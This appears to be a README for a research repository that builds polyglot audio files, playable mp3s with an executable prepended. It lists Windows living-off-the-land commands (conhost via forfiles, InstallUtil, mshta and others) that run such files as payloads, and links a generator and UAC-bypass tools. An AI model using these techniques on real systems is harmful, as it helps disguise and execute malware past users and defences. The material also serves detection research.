# PolygLOtL: polyglot (audio) files using living-off-the-land binary proxy execution techniques

## PoCs
- complete list of living-off-the-land binaries, scripts and libraries: https://lolbas-project.github.io/#/execute
- payload is delivered as polyglot audio file (e.g. playable mp3 file), a working proof of concept is provided plus implemented generator:

| execution example | polyglot format | proof of concept | command to generate example |
| --- | --- | --- | --- |
| `conhost.exe <file>.[mp3/ogg]` | prepending of executable (`.exe`) | [[example file](./io/paserak_polygLotL-conhost-prepend-1b85ac09.mp3)] [[view details](./docs/polyglot_exe/README.md)] | `./polyglotl io/<file> conhost prepend` |



- cli [[view docs](./docs/polyglotl)]
- conhost.exe (forfiles /p c:\windows\system32 /m notepad.exe /c "cmd /c conhost C:\Users\bern_\Desktop\test.mp3")
- control.exe
- hh.exe [[T1218.001](https://attack.mitre.org/techniques/T1218/001/)] [[view docs](./docs/mshta)]
- C:\Windows\Microsoft.NET\Framework\v4.0.30319\InstallUtil.exe /U .\dotnet.mp3
- mshta.exe [[T1218.005](https://attack.mitre.org/techniques/T1218/005/)] [[view docs](./docs/mshta)]
- regsvr32.exe
- rundll32.exe
- explorer.exe FUNKTIONIERT NICHT; SPIELT MP3 AB


current: https://lolbas-project.github.io/#/execute msiexec
not tested: mmc.exe 

## YARA rules


## references
- LOtL database: https://github.com/LOLBAS-Project/LOLBAS
- system binary proxy execution: https://attack.mitre.org/techniques/T1218/
- social engineering toolkit: https://github.com/trustedsec/social-engineer-toolkit
- polyglot detector: https://github.com/Polydet/polydet
- polyglot databsse: https://github.com/Polydet/polyglot-database
- UAC bypass: https://github.com/hfiref0x/UACME
